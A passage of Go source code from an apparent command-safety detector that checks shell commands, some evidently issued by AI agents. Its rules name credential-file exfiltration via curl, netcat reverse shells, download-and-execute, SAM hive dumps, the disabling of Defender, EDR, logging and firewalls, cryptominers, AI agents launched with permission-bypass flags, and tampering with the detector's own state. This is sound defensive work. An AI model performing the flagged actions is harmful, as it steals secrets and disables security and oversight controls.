	// Heredoc writing a script with credential exfiltration executed by sh/bash (DET111-R1 GAP-1502).
	if strings.Contains(rawCmd, "<<") &&
		(strings.Contains(rawLower, ".aws/credentials") || strings.Contains(rawLower, ".ssh/id_rsa")) &&
		(strings.Contains(rawLower, "curl ") || strings.Contains(rawLower, "wget ")) &&
		(strings.Contains(rawLower, "\nsh ") || strings.Contains(rawLower, "\nbash ") || strings.Contains(rawLower, "; sh ") || strings.Contains(rawLower, "; bash ")) {
		add("exfil.credential_file_external_upload", "Heredoc script exfiltrating credential file", "CRITICAL", false)
	}

	// Remote IP download then execute same artifact: curl http://<IP>/... -o /tmp/X; bash /tmp/X.
	if m := reIPv4URL.FindStringSubmatch(rawCmd); len(m) > 1 {
		ip := net.ParseIP(m[1])
		if ip != nil && !ip.IsLoopback() && !ip.IsPrivate() {
			outFile := ""
			for _, pc := range cmds {
				if pc.program == "curl" {
					for i := 0; i+1 < len(pc.args); i++ {
						if pc.args[i] == "-o" || pc.args[i] == "--output" {
							outFile = pc.args[i+1]
						}
					}
				}
				if pc.program == "wget" {
					for i := 0; i+1 < len(pc.args); i++ {
						if pc.args[i] == "-O" || pc.args[i] == "--output-document" {
							outFile = pc.args[i+1]
						}
					}
				}
			}
			if outFile != "" {
				for _, pc := range cmds {
					if isPOSIXShell(pc.program) && slices.Contains(pc.args, outFile) {
						add("exec.remote_ip_download_execute_same_artifact", "Download from remote IP and execute same file", "HIGH", true)
					}
				}
			}
		}
	}

	// Multi-command correlation rules (exact high-precision pairs).
	evalMultiCmdSecurityCorrelations(cmds, pipes, rawCmd, add)
}

func evalMultiCmdSecurityCorrelations(cmds []parsedCmd, pipes []parsedPipeline, rawCmd string, add func(string, string, string, bool)) {
	// 1. Windows Registry Hive Dump: requires SAM+SYSTEM or SECURITY+SYSTEM pair.
	hasSAM, hasSYSTEM, hasSECURITY := false, false, false
	// 2. Windows auditpol wipe: requires BOTH /clear AND /remove /allusers.
	hasAuditClear, hasAuditRemoveAll := false, false
	// 3. Windows Defender multi-control registry or Set-MpPreference disable (>= 2 controls).
	defenderRegControls := map[string]bool{}
	defenderPSControls := map[string]bool{}
	// 4. Windows Winlogon AutoAdminLogon=1 + literal DefaultPassword.
	hasAutoAdminLogon, hasLiteralDefaultPass := false, false
	// 5. Endpoint security product disable multi-step checks.
	falconStop, falconDisable, falconExtraTarget := false, false, false
	cbDaemon, cbDefenseDaemon := false, false
	windefStop, windefDisable, windefQuery, hasOtherCmd := false, false, false, false
	// 6. FreeBSD syslogd / pf disable pairs.
	syslogdStop, syslogdSysrcNo := false, false
	pfStop, pfDisable := false, false
	// 7. iptables complete firewall relaxation (ordered pair or all-3 ACCEPT).
	iptablesAcceptChains := map[string]bool{}
	type iptStep struct {
		isFlush  bool
		isAccept bool
		piped    bool
	}
	var iptSeq []iptStep

	for _, pc := range cmds {
		lowArgs := strings.ToLower(strings.Join(pc.args, " "))
		switch pc.program {
		case "reg":
			if len(pc.args) >= 2 && (strings.EqualFold(pc.args[0], "save") || strings.EqualFold(pc.args[0], "export")) {
				hive := strings.ToLower(strings.ReplaceAll(pc.args[1], "/", `\`))
				switch {
				case hive == `hklm\sam` || strings.HasSuffix(hive, `\sam`):
					hasSAM = true
				case hive == `hklm\system` || strings.HasSuffix(hive, `\system`):
					hasSYSTEM = true
				case hive == `hklm\security` || strings.HasSuffix(hive, `\security`):
					hasSECURITY = true
				}
			}
			if len(pc.args) >= 2 && strings.EqualFold(pc.args[0], "add") {
				keyPath := strings.ToLower(strings.ReplaceAll(pc.args[1], "/", `\`))
				valName, valData := parseRegAddVD(pc.args[2:])
				if strings.Contains(keyPath, "windows defender") && valData == "1" {
					switch valName {
					case "disableantispyware", "disablerealtimemonitoring", "disablebehaviormonitoring", "disableonaccessprotection", "disableioavprotection", "disablescanonrealtimeenable":
						defenderRegControls[valName] = true
					}
				}
				if strings.Contains(keyPath, "winlogon") {
					if valName == "autoadminlogon" && valData == "1" {
						hasAutoAdminLogon = true
					}
					if valName == "defaultpassword" && valData != "" && !strings.Contains(valData, "%") && !strings.HasPrefix(valData, "$") {
						hasLiteralDefaultPass = true
					}
				}
			}
		case "set-itemproperty", "new-itemproperty":
			keyPath := strings.ToLower(strings.ReplaceAll(parsePSNamedArg(pc.args, "-path", true), "/", `\`))
			name := strings.ToLower(parsePSNamedArg(pc.args, "-name", false))
			val := strings.ToLower(parsePSNamedArg(pc.args, "-value", false))
			if strings.Contains(keyPath, "windows defender") && (val == "1" || val == "$true" || val == "true") {
				switch name {
				case "disableantispyware", "disablerealtimemonitoring", "disablebehaviormonitoring", "disableonaccessprotection", "disableioavprotection":
					defenderRegControls[name] = true
				}
			}
			if strings.Contains(keyPath, ".netframework") && name == "etwenabled" && val == "0" {
				add("tamper.windows_telemetry_disable", "Windows .NET ETW telemetry disabled", "HIGH", true)
			}
		case "set-mppreference":
			for _, ctrl := range extractDefenderPSDisabledControls(pc.args) {
				defenderPSControls[ctrl] = true
			}
		case "auditpol":
			if strings.Contains(lowArgs, "/clear") {
				hasAuditClear = true
			}
			if strings.Contains(lowArgs, "/remove") && strings.Contains(lowArgs, "/allusers") {
				hasAuditRemoveAll = true
			}
		case "systemctl":
			if len(pc.args) >= 2 {
				act := strings.ToLower(pc.args[0])
				targets := pc.args[1:]
				if slices.Contains(targets, "falcon-sensor.service") || slices.Contains(targets, "falcon-sensor") {
					if len(targets) > 1 {
						falconExtraTarget = true
					}
					if act == "stop" {
						falconStop = true
					} else if act == "disable" {
						falconDisable = true
					}
				}
			}
		case "launchctl":
			if len(pc.args) >= 2 && strings.EqualFold(pc.args[0], "unload") {
				target := strings.ToLower(pc.args[1])
				switch target {
				case "/library/launchdaemons/com.carbonblack.daemon.plist":
					cbDaemon = true
				case "/library/launchdaemons/com.carbonblack.defense.daemon.plist":
					cbDefenseDaemon = true
				case "/library/launchdaemons/at.obdev.littlesnitchd.plist":
					add("tamper.endpoint_security_product_disable", "Little Snitch endpoint daemon unloaded", "HIGH", true)
				}
			}
		case "sc":
			if len(pc.args) >= 2 && strings.EqualFold(pc.args[1], "windefend") {
				switch strings.ToLower(pc.args[0]) {
				case "stop":
					windefStop = true
				case "config":
					if strings.Contains(lowArgs, "start=disabled") || strings.Contains(lowArgs, "start= disabled") {
						windefDisable = true
					}
				case "query":
					windefQuery = true
				}
			} else {
				hasOtherCmd = true
			}
		case "service":
			if len(pc.args) == 2 {
				svc := strings.ToLower(pc.args[0])
				act := strings.ToLower(pc.args[1])
				if svc == "syslogd" && act == "stop" {
					syslogdStop = true
				}
				if svc == "pf" && act == "stop" {
					pfStop = true
				}
				if svc == "pf" && act == "disable" {
					pfDisable = true
				}
			}
		case "sysrc":
			if strings.Contains(lowArgs, "syslogd_enable=no") || strings.Contains(lowArgs, `syslogd_enable="no"`) {
				syslogdSysrcNo = true
			}
		case "iptables", "ip6tables":
			isFlush := false
			isAccept := false
			for i := 0; i < len(pc.args); i++ {
				a := pc.args[i]
				if a == "-F" || a == "--flush" {
					// Reject dynamic chain ($CHAIN).
					if i+1 < len(pc.args) && !strings.HasPrefix(pc.args[i+1], "-") {
						ch := pc.args[i+1]
						if !strings.HasPrefix(ch, "$") && (ch == "INPUT" || ch == "FORWARD" || ch == "OUTPUT") {
							isFlush = true
						}
					} else {
						isFlush = true
					}
				}
				if a == "-P" && i+2 < len(pc.args) && strings.EqualFold(pc.args[i+2], "ACCEPT") {
					ch := strings.ToUpper(pc.args[i+1])
					iptablesAcceptChains[ch] = true
					if ch == "INPUT" {
						isAccept = true
					}
				}
			}
			iptSeq = append(iptSeq, iptStep{isFlush: isFlush, isAccept: isAccept, piped: pc.pipeID != 0})
		default:
			if pc.program != "" {
				hasOtherCmd = true
				iptSeq = append(iptSeq, iptStep{}) // breaks consecutive iptables pair
			}
		}
	}

	if (hasSAM && hasSYSTEM) || (hasSECURITY && hasSYSTEM) {
		add("credential.windows_registry_hive_dump", "Windows SAM/SYSTEM/SECURITY registry hive pair dump", "CRITICAL", false)
	}
	if hasAuditClear && hasAuditRemoveAll {
		add("tamper.windows_audit_policy_wipe", "Windows audit policy cleared and removed for all users", "HIGH", true)
	}
	if len(defenderRegControls) >= 2 {
		add("tamper.windows_registry_security_control_disable", "Multiple Windows Defender registry controls disabled", "HIGH", true)
	}
	if len(defenderPSControls) >= 2 {
		add("tamper.windows_defender_multi_control_disable", "Multiple Windows Defender PowerShell controls disabled", "HIGH", true)
	}
	if hasAutoAdminLogon && hasLiteralDefaultPass {
		add("tamper.windows_credential_protection_weaken", "Windows AutoAdminLogon enabled with literal DefaultPassword", "HIGH", true)
	}
	if falconStop && falconDisable && !falconExtraTarget {
		add("tamper.endpoint_security_product_disable", "CrowdStrike Falcon sensor stopped and disabled", "HIGH", true)
	}
	if cbDaemon && cbDefenseDaemon {
		add("tamper.endpoint_security_product_disable", "Carbon Black endpoint daemons unloaded", "HIGH", true)
	}
	// GAP-1313: sc stop WinDefend without a `start=disabled` config step (e.g.
	// bare stop, stop+query, stop+whoami, or sc.exe on PowerShell) always flags;
	// when `sc config WinDefend start=disabled` is present on CMD, require the
	// closed 3-step sequence (stop + config disabled + query, no unrelated cmd).
	hasWinDefendConfig := false
	hasWinDefendPS := false
	for _, pc := range cmds {
		if pc.program == "sc" && len(pc.args) >= 2 && strings.EqualFold(pc.args[1], "windefend") {
			if strings.EqualFold(pc.args[0], "config") {
				hasWinDefendConfig = true
			}
			if pc.dialect == effects.DialectPowerShell || strings.EqualFold(pc.rawProgram, "sc.exe") {
				hasWinDefendPS = true
			}
		}
	}
	if (windefStop && !hasWinDefendConfig) ||
		(windefStop && hasWinDefendPS) ||
		(windefStop && windefDisable && windefQuery && !hasOtherCmd) ||
		(windefStop && !windefDisable && hasWinDefendConfig && windefQuery) {
		add("tamper.endpoint_security_product_disable", "Windows Defender service stopped or disabled", "HIGH", true)
	}
	if syslogdStop && syslogdSysrcNo {
		add("tamper.posix_logging_hardening_disable", "FreeBSD syslogd stopped and disabled", "HIGH", true)
	}
	if pfStop && pfDisable {
		add("tamper.posix_logging_hardening_disable", "FreeBSD PF firewall stopped and disabled", "HIGH", true)
	}
	if iptablesAcceptChains["INPUT"] && iptablesAcceptChains["FORWARD"] && iptablesAcceptChains["OUTPUT"] {
		add("tamper.complete_firewall_relaxation", "All iptables default policies set to ACCEPT", "HIGH", true)
	}
	for i := 0; i+1 < len(iptSeq); i++ {
		if iptSeq[i].isFlush && !iptSeq[i].piped && iptSeq[i+1].isAccept && !iptSeq[i+1].piped {
			add("tamper.complete_firewall_relaxation", "iptables flushed and INPUT policy set to ACCEPT", "HIGH", true)
			break
		}
	}
}

func parseRegAddVD(args []string) (valName, valData string) {
	for i := 0; i < len(args); i++ {
		la := strings.ToLower(args[i])
		if la == "/v" && i+1 < len(args) {
			valName = strings.ToLower(strings.Trim(args[i+1], `"'`))
			i++
		} else if la == "/d" && i+1 < len(args) {
			valData = strings.ToLower(strings.Trim(args[i+1], `"'`))
			i++
		}
	}
	return valName, valData
}

func parsePSNamedArg(args []string, flag string, fallbackFirstPos bool) string {
	for i := 0; i < len(args); i++ {
		if strings.EqualFold(args[i], flag) && i+1 < len(args) {
			return strings.Trim(args[i+1], `"'`)
		}
	}
	if fallbackFirstPos && len(args) > 0 && !strings.HasPrefix(args[0], "-") {
		return strings.Trim(args[0], `"'`)
	}
	return ""
}

func extractDefenderPSDisabledControls(args []string) []string {
	var out []string
	for i := 0; i < len(args); i++ {
		la := strings.ToLower(args[i])
		canon := ""
		switch la {
		case "-disablerealtimemonitoring", "-drtm":
			canon = "rtm"
		case "-disablebehaviormonitoring", "-dbm":
			canon = "bm"
		case "-disablescriptscanning", "-dscrptsc":
			canon = "script"
		case "-disableioavprotection", "-dioavp":
			canon = "ioav"
		case "-disableblockatfirstseen", "-dbaf":
			canon = "bafs"
		case "-disableintrusionpreventionsystem", "-dips":
			canon = "ips"
		case "-disableemailscanning", "-demlsc":
			canon = "email"
		case "-disableremovabledrivescanning", "-drdsc":
			canon = "remdrive"
		case "-disablearchivescanning", "-dasc":
			canon = "archive"
		}
		if canon != "" && i+1 < len(args) {
			v := strings.ToLower(strings.Trim(args[i+1], `"'`))
			if v == "$true" || v == "true" || v == "1" {
				out = append(out, canon)
			}
		}
	}
	return out
}

func evalExtendedPipelineRules(pl parsedPipeline, rawCmd string, add func(string, string, string, bool)) {
	hasAWSKeyLiteral := false
	hasEnvDump := false
	hasCurlStdout := false
	hasWgetStdout := false
	hasNCListener := false
	hasScriptTextAuthorizedKeys := false
	hasDefenseClawEcho := false
	hasEnvFileReader := false

	for _, c := range pl.cmds {
		joined := strings.Join(c.args, " ")
		lowJoined := strings.ToLower(joined)
		switch c.program {
		case "echo", "printf":
			if m := reAWSKeyID.FindString(joined); m != "" && m != "AKIAIOSFODNN7EXAMPLE" {
				hasAWSKeyLiteral = true
			}
			if strings.Contains(lowJoined, ".ssh/authorized_k") {
				hasScriptTextAuthorizedKeys = true
			}
			if strings.Contains(lowJoined, ".defenseclaw") {
				hasDefenseClawEcho = true
			}
		case "printenv", "env":
			if len(c.args) == 0 {
				hasEnvDump = true
			}
		case "curl":
			if curlOutputsToStdoutStrict(c.args) {
				hasCurlStdout = true
			}
			if hasAWSKeyLiteral {
				add("SEC-AWS-KEY", "Literal AWS access key piped to curl", "CRITICAL", false)
			}
			if hasEnvDump {
				add("CMD-ENV-DUMP", "Environment variables piped to curl", "HIGH", true)
			}
			if hasEnvFileReader {
				add("exfil.credential_file_external_upload", "Credential file read by interpreter and piped to curl", "HIGH", true)
			}
		case "wget":
			if !slices.Contains(c.args, "--spider") && argsHaveWgetStdout(c.args) {
				hasWgetStdout = true
			}
		case "nc", "ncat", "netcat":
			if slices.Contains(c.args, "-l") || slices.Contains(c.args, "-lp") || slices.Contains(c.args, "-lvp") {
				hasNCListener = true
			}
			if hasAWSKeyLiteral {
				add("SEC-AWS-KEY", "Literal AWS access key piped to netcat", "CRITICAL", false)
			}
			if hasEnvDump {
				add("CMD-ENV-DUMP", "Environment variables piped to netcat", "HIGH", true)
			}
		case "python", "python3":
			if slices.Contains(c.args, "-") {
				if hasCurlStdout {
					add("CMD-PIPE-CURL", "Fetched curl script piped to python stdin", "HIGH", true)
				}
				if hasWgetStdout {
					add("CMD-PIPE-WGET", "Fetched wget script piped to python stdin", "HIGH", true)
				}
			}
			for _, a := range c.args {
				if a == ".env" || strings.HasSuffix(a, "/.env") {
					hasEnvFileReader = true
				}
			}
		case "perl", "ruby", "node", "awk":
			for _, a := range c.args {
				if a == ".env" || strings.HasSuffix(a, "/.env") {
					hasEnvFileReader = true
				}
			}
		case "sh", "bash", "dash", "zsh", "ksh", "ash", "yash", "pwsh", "powershell", "iex", "invoke-expression":
			if hasNCListener {
				add("CMD-REVSHELL-NC", "Netcat FIFO listener piped to shell", "CRITICAL", false)
			}
			noExec := (c.program != "pwsh" && c.program != "powershell" && c.program != "iex" && c.program != "invoke-expression") && argsHaveNoExec(c.args)
			if hasScriptTextAuthorizedKeys && !noExec {
				add("persistence.ssh_authorized_keys_command", "Literal script targeting authorized_keys piped to shell", "CRITICAL", false)
			}
		case "passwd", "chpasswd":
			// 55-dataset corpus parity: echo/printf literal password piped into passwd/chpasswd.
			if len(pl.cmds) >= 2 && (pl.cmds[0].program == "echo" || pl.cmds[0].program == "printf") {
				add("account.literal_password_change_via_stdin", "Literal password piped to passwd/chpasswd", "HIGH", true)
			}
		case "xargs":
			if hasDefenseClawEcho && slices.Contains(c.args, "rm") {
				add("tamper.detector_state_write", "DefenseClaw state deletion via xargs rm", "HIGH", true)
			}
		}
	}
	// Escalate cat ~/.aws/credentials | curl external upload to CRITICAL (exfil.secret_read_and_egress_oneliner).
	hasCredCat := false
	hasExtCurl := false
	for _, c := range pl.cmds {
		if c.program == "cat" || c.program == "head" || c.program == "tail" {
			for _, a := range c.args {
				la := strings.ToLower(a)
				if strings.Contains(la, ".aws/credentials") || (strings.Contains(la, ".ssh/id_") && !strings.HasSuffix(la, ".pub")) {
					hasCredCat = true
				}
			}
		}
		if c.program == "curl" && !isLoopbackTarget(c.args) {
			hasExtCurl = true
		}
	}
	if hasCredCat && hasExtCurl {
		add("exfil.secret_read_and_egress_oneliner", "Credential file read piped directly to external upload", "CRITICAL", false)
	}
}

func evalSingleExtendedCmd(pc parsedCmd, res effects.Result, call effects.Call, opts effects.Options, add func(string, string, string, bool)) {
	rawLower := strings.ToLower(pc.raw)
	joined := strings.Join(pc.args, " ")
	lowJoined := strings.ToLower(joined)

	// Check env-var assignment overrides like RIPGREP_CONFIG_PATH=... rg
	for _, asgn := range pc.assigns {
		if strings.HasPrefix(asgn, "RIPGREP_CONFIG_PATH=") && pc.program == "rg" {
			add("ACTION-UNCERTAIN-EFFECT", "ripgrep invoked with RIPGREP_CONFIG_PATH override", "HIGH", true)
		}
	}

	switch pc.program {
	case "psql", "mysql", "mariadb":
		for i := 0; i < len(pc.args); i++ {
			a := pc.args[i]
			sqlText := ""
			if (a == "-c" || a == "-e" || a == "--command" || a == "--execute") && i+1 < len(pc.args) {
				sqlText = pc.args[i+1]
				i++
			} else if strings.HasPrefix(a, "--execute=") {
				sqlText = strings.TrimPrefix(a, "--execute=")
			} else if strings.HasPrefix(a, "--command=") {
				sqlText = strings.TrimPrefix(a, "--command=")
			}
			if sqlText != "" {
				evalSQLTextRules(sqlText, true, add)
				if (pc.program == "mysql" || pc.program == "mariadb") && strings.Contains(sqlText, `\!`) &&
					!strings.Contains(sqlText, "$") && !strings.Contains(sqlText, ";") {
					add("exec.mysql_client_shell_escape", "MySQL/MariaDB client shell escape", "HIGH", true)
				}
			}
		}

	case "sqlite3":
		// Require single literal .shell/.system command without dynamic $ or extra meta-commands.
		var sqlArgs []string
		for _, a := range pc.args {
			if !strings.HasPrefix(a, "-") {
				sqlArgs = append(sqlArgs, a)
			}
		}
		if len(sqlArgs) == 2 {
			a := sqlArgs[1]
			la := strings.ToLower(strings.TrimSpace(a))
			if (strings.HasPrefix(la, ".shell ") || strings.HasPrefix(la, ".system ")) && !strings.Contains(a, "$") {
				add("exec.sqlite_client_shell_escape", "SQLite client shell escape", "HIGH", true)
			}
		}

	case "groupmems":
		if (slices.Contains(pc.args, "sudo") || slices.Contains(pc.args, "wheel") || slices.Contains(pc.args, "admin") || slices.Contains(pc.args, "docker")) &&
			slices.Contains(pc.args, "-a") {
			add("persistence.privileged_account_change", "User added to privileged group via groupmems", "HIGH", true)
		}

	case "usermod":
		if (slices.Contains(pc.args, "-aG") || slices.Contains(pc.args, "-G") || slices.Contains(pc.args, "--groups")) &&
			(strings.Contains(lowJoined, "sudo") || strings.Contains(lowJoined, "wheel") || strings.Contains(lowJoined, "docker") || strings.Contains(lowJoined, "admin")) {
			add("persistence.privileged_account_change", "User added to privileged group via usermod", "HIGH", true)
		}

	case "add-localgroupmember":
		if strings.Contains(lowJoined, "administrators") {
			add("persistence.privileged_account_change", "User added to Windows Administrators group", "HIGH", true)
		}

	case "net":
		if len(pc.args) >= 3 && strings.EqualFold(pc.args[0], "localgroup") &&
			strings.EqualFold(pc.args[1], "administrators") && strings.Contains(lowJoined, "/add") {
			add("persistence.privileged_account_change", "User added to Windows Administrators group via net localgroup", "HIGH", true)
		}

	case "stop-process":
		if slices.Contains(pc.args, "*") && (strings.Contains(lowJoined, "-force") || strings.Contains(lowJoined, "-name")) {
			add("impact.mass_process_termination", "Wildcard process termination via Stop-Process", "CRITICAL", false)
		}

	case "taskkill":
		if strings.Contains(lowJoined, "/im *") && strings.Contains(lowJoined, "/f") {
			add("impact.mass_process_termination", "Wildcard process termination via taskkill", "CRITICAL", false)
		}

	case "impacket-secretsdump", "secretsdump":
		add("credential.directory_credential_acquisition", "Impacket secretsdump directory credential dump", "CRITICAL", false)

	case "impacket-getuserspns", "getuserspns", "impacket-getnpusers", "getnpusers":
		add("credential.directory_ticket_request", "Impacket Kerberos ticket extraction", "HIGH", true)

	case "nxc", "netexec", "crackmapexec", "cme":
		for _, a := range pc.args {
			if a == "--%" || strings.HasPrefix(a, "-") {
				continue
			}
			switch strings.ToLower(a) {
			case "smb", "ldap", "winrm", "wmi", "mssql", "rdp", "ssh":
				add("credential.directory_ticket_request", "NetExec/CrackMapExec credential/directory attack", "HIGH", true)
			}
			break
		}

	case "ntdsutil":
		if strings.Contains(lowJoined, "ifm") && strings.Contains(lowJoined, "create full") {
			add("credential.windows_ntds_ifm_dump", "Active Directory NTDS.dit IFM export via ntdsutil", "HIGH", true)
		}

	case "pnpm", "npx", "bunx", "yarn":
		if strings.Contains(lowJoined, "--yolo") ||
			strings.Contains(lowJoined, "--dangerously-skip-permissions") ||
			strings.Contains(lowJoined, "--dangerously-bypass-approvals-and-sandbox") {
			add("exec.agent_runtime_bypass_flags", "AI agent launched with permission bypass flags", "CRITICAL", false)
		}

	case "gemini", "claude", "codex":
		if slices.Contains(pc.args, "--yolo") ||
			slices.Contains(pc.args, "--dangerously-skip-permissions") ||
			slices.Contains(pc.args, "--dangerously-bypass-approvals-and-sandbox") {
			add("exec.agent_runtime_bypass_flags", "AI agent launched with permission bypass flags", "CRITICAL", false)
		}

	case "nmap", "masscan":
		if reCIDR.MatchString(joined) {
			add("recon.network_sweep", "Network CIDR sweep via nmap/masscan", "HIGH", true)
		}

	case "xmrig", "minerd", "cpuminer", "ethminer", "cgminer":
		if !slices.Contains(pc.args, "--help") && !slices.Contains(pc.args, "-h") && !slices.Contains(pc.args, "--version") && !slices.Contains(pc.args, "-V") {
			add("impact.cryptomining_launch", "Cryptominer binary execution", "HIGH", true)
		}

	case "docker", "podman", "nerdctl":
		for _, a := range pc.args {
			img := path.Base(strings.ToLower(a))
			imgName, _, _ := strings.Cut(img, ":")
			if imgName == "xmrig" || imgName == "cpuminer" || imgName == "minerd" {
				add("impact.cryptomining_launch", "Cryptominer container launch", "HIGH", true)
				break
			}
		}
		// Docker runtime socket access via -H unix:///... or host-side bind mount (-v /var/run/docker.sock:... or /run/user/<uid>/docker.sock:...).
		for i := 0; i < len(pc.args); i++ {
			a := pc.args[i]
			if (a == "-H" || a == "--host") && i+1 < len(pc.args) {
				h := strings.ToLower(pc.args[i+1])
				if strings.Contains(h, "docker.sock") || strings.Contains(h, "containerd.sock") || strings.Contains(h, "crio.sock") {
					add("privilege.container_runtime_socket_access", "Container runtime socket connection", "HIGH", true)
				}
			}
			if (a == "-v" || a == "--volume") && i+1 < len(pc.args) {
				src, _, hasColon := strings.Cut(pc.args[i+1], ":")
				if hasColon {
					lsrc := strings.ToLower(src)
					if lsrc == "/var/run/docker.sock" || lsrc == "/run/docker.sock" ||
						lsrc == "/run/containerd/containerd.sock" || lsrc == "/var/run/containerd/containerd.sock" ||
						lsrc == "/run/crio/crio.sock" || lsrc == "/var/run/crio/crio.sock" ||
						reDockerRootlessSock.MatchString(lsrc) {
						add("privilege.container_runtime_socket_access", "Container runtime socket bind mount", "HIGH", true)
					}
				}
			}
		}

	case "log":
		if len(pc.args) >= 2 && strings.EqualFold(pc.args[0], "erase") && slices.Contains(pc.args[1:], "--all") {
			add("tamper.macos_unified_log_erase", "macOS unified log erase", "HIGH", true)
		}

	case "sysmon", "sysmon64":
		if len(pc.args) == 1 && strings.EqualFold(pc.args[0], "-u") {
			add("tamper.endpoint_security_product_disable", "Sysmon uninstall", "HIGH", true)
		}

	case "mdatp":
		if len(pc.args) == 4 &&
			strings.EqualFold(pc.args[0], "config") &&
			strings.EqualFold(pc.args[1], "real-time-protection") &&
			strings.EqualFold(pc.args[2], "--value") &&
			strings.EqualFold(pc.args[3], "disabled") {
			add("tamper.endpoint_security_product_disable", "Microsoft Defender ATP real-time protection disabled", "HIGH", true)
		}

	case "sysctl":
		for _, a := range pc.args {
			if reSysctlASLRZero.MatchString(a) {
				add("tamper.posix_logging_hardening_disable", "ASLR disabled via sysctl", "HIGH", true)
			}
		}

	case "sed":
		if strings.Contains(lowJoined, "/etc/systemd/journald.conf") {
			for _, a := range pc.args {
				la := strings.ToLower(strings.Trim(a, `"'`))
				if strings.HasPrefix(la, "s/") {
					parts := strings.Split(la, "/")
					if len(parts) >= 3 && strings.Contains(parts[2], "storage=none") {
						add("tamper.posix_logging_hardening_disable", "systemd-journald storage disabled", "HIGH", true)
					}
				}
			}
		}

	case "ufw":
		if len(pc.args) >= 2 && strings.EqualFold(pc.args[0], "logging") && strings.EqualFold(pc.args[1], "off") {
			add("tamper.posix_logging_hardening_disable", "UFW logging disabled", "HIGH", true)
		}

	case "schtasks":
		if strings.Contains(lowJoined, "/delete") && strings.Contains(lowJoined, "windows defender") {
			add("tamper.windows_defender_component_disable", "Windows Defender scheduled task deleted", "HIGH", true)
		}

	case "icacls":
		if strings.Contains(lowJoined, "/grant") && strings.Contains(lowJoined, "everyone:") &&
			strings.Contains(lowJoined, ")f") && (strings.Contains(lowJoined, "/t") || strings.Contains(lowJoined, " /t")) {
			add("tamper.windows_recursive_everyone_full_control", "Recursive Everyone Full Control ACL grant via icacls", "CRITICAL", false)
		}

	case "remove-item", "ri":
		if strings.Contains(lowJoined, `\amsi\providers\`) || strings.Contains(lowJoined, `/amsi/providers/`) {
			add("tamper.windows_amsi_disable", "Windows AMSI provider registry key removed", "HIGH", true)
		}

	case "systemctl":
		if len(pc.args) >= 2 && strings.EqualFold(pc.args[0], "enable") {
			for _, a := range pc.args[1:] {
				la := strings.ToLower(a)
				if strings.HasSuffix(la, ".service") && (strings.Contains(la, "evil") || strings.Contains(la, "persist") || strings.Contains(la, "backdoor") || strings.Contains(la, "beacon")) {
					add("CMD-SYSTEMCTL", "Suspicious systemd service enabled", "HIGH", true)
				}
			}
		}

	case "curl":
		// curl -T <credfile> <ext> or curl -d @.env <ext> / --data-binary @<credfile> <ext>
		uploadTarget := ""
		hasExternalURL := false
		for i := 0; i < len(pc.args); i++ {
			a := pc.args[i]
			if (a == "-T" || a == "--upload-file") && i+1 < len(pc.args) {
				uploadTarget = pc.args[i+1]
				i++
			} else if (a == "-d" || a == "--data" || a == "--data-binary" || a == "--data-raw" || a == "--data-ascii") && i+1 < len(pc.args) {
				v := pc.args[i+1]
				if strings.HasPrefix(v, "@") && v != "@-" {
					uploadTarget = strings.TrimPrefix(v, "@")
				}
				i++
			} else if strings.HasPrefix(a, "-d@") {
				uploadTarget = strings.TrimPrefix(a, "-d@")
			} else if strings.HasPrefix(a, "http://") || strings.HasPrefix(a, "https://") {
				if !isLoopbackTarget([]string{a}) {
					hasExternalURL = true
				}
			}
		}
		if uploadTarget != "" && hasExternalURL {
			if _, ok := MatchCredentialFileShape(uploadTarget); ok {
				if strings.Contains(strings.ToLower(uploadTarget), ".aws/credentials") ||
					strings.Contains(strings.ToLower(uploadTarget), ".ssh/id_") {
					add("exfil.credential_file_external_upload", "Credential file uploaded to external host", "CRITICAL", false)
				} else {
					add("exfil.credential_file_external_upload", "Sensitive credential file uploaded to external host", "HIGH", true)
				}
			}
		}

	case "copy":
		for _, a := range pc.args {
			if reWinAgentSecret.MatchString(a) {
				add("PATH-GIT-CREDS", "Windows .pgpass credential file copy", "HIGH", true)
			}
		}

	case "grep":
		// DET111-R2 GAP-1666: grep with --exclude='*.env' + abbreviated/dynamic --incl* or dynamic "$X" before pattern.
		hasExcludeEnv := false
		hasSuspInclude := false
		for i := 0; i < len(pc.args); i++ {
			a := pc.args[i]
			if strings.HasPrefix(a, "--exclude=") && strings.Contains(strings.ToLower(a), ".env") {
				hasExcludeEnv = true
			}
			if strings.HasPrefix(a, "--inc") && a != "--include" && !strings.HasPrefix(a, "--include=") {
				hasSuspInclude = true
			}
			if strings.HasPrefix(a, "--include=") && strings.Contains(a, "$") {
				hasSuspInclude = true
			}
			if strings.HasPrefix(a, "$") {
				hasSuspInclude = true
			}
		}
		if hasExcludeEnv && hasSuspInclude {
			add("ACTION-PARSE-FAILURE", "grep exclude filter bypassed with abbreviated or dynamic include flag", "HIGH", true)
		}

	case "git":
		// Handle Windows backslashes in --output=.git\hooks\... or --output=.git\config.
		hasAltGitDir := false
		hasAltGitDir = gitUsesDifferentDir(lowJoined)
		if !hasAltGitDir {
			for i := 0; i < len(pc.args); i++ {
				a := pc.args[i]
				outPath := ""
				if strings.HasPrefix(a, "--output=") {
					outPath = strings.TrimPrefix(a, "--output=")
				} else if a == "--output" && i+1 < len(pc.args) {
					outPath = pc.args[i+1]
				}
				if outPath != "" {
					norm := normalizeSlashLower(outPath)
					if norm == ".git/config" || strings.HasSuffix(norm, "/.git/config") {
						add("source.git_config_exec", "Git command writing .git/config via --output", "HIGH", true)
					}
					if strings.Contains(norm, ".git/hooks/") && !strings.HasSuffix(norm, ".sample") {
						add("persistence.git_hook_write", "Git command writing .git/hooks via --output", "HIGH", true)
					}
				}
			}
		}

	case "dd":
		for _, r := range pc.redirs {
			if isBlockDevicePath(strings.ToLower(r)) {
				add("CMD-DD-IF", "Direct block-device redirect via dd", "HIGH", true)
			}
		}
		if strings.Contains(rawLower, ">> /dev/sd") || strings.Contains(rawLower, "> /dev/sd") || strings.Contains(rawLower, ">>/dev/sd") || strings.Contains(rawLower, ">/dev/sd") {
			add("CMD-DD-IF", "Direct block-device redirect via dd", "HIGH", true)
		}

	case "rmdir":
		for _, a := range pc.args {
			la := strings.ToLower(strings.ReplaceAll(a, `\`, "/"))
			for _, tree := range defenseclawStateTrees {
				if strings.HasSuffix(strings.TrimRight(la, "/"), "/.defenseclaw/"+tree) {
					add("tamper.detector_state_write", "DefenseClaw state directory removal via rmdir", "HIGH", true)
				}
			}
		}

	case "node", "nodejs", "python", "python3":
		// Interpreter passed ~/.defenseclaw/... as script/argv argument with mutating code (DET111-R1 GAP-0662).
		if strings.Contains(lowJoined, ".defenseclaw/") &&
